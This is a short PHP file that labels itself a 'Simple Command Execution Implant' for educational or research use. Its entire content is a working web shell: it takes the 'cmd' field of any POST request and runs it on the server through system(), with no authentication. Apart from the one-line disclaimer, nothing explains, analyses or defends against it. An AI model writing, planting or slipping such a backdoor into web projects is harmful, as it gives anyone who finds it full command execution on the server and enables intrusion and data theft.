<?php
// Simple Command Execution Implant
// For educational/research purposes only
if (isset($_POST['cmd'])) {
    system($_POST['cmd']);
}
?>
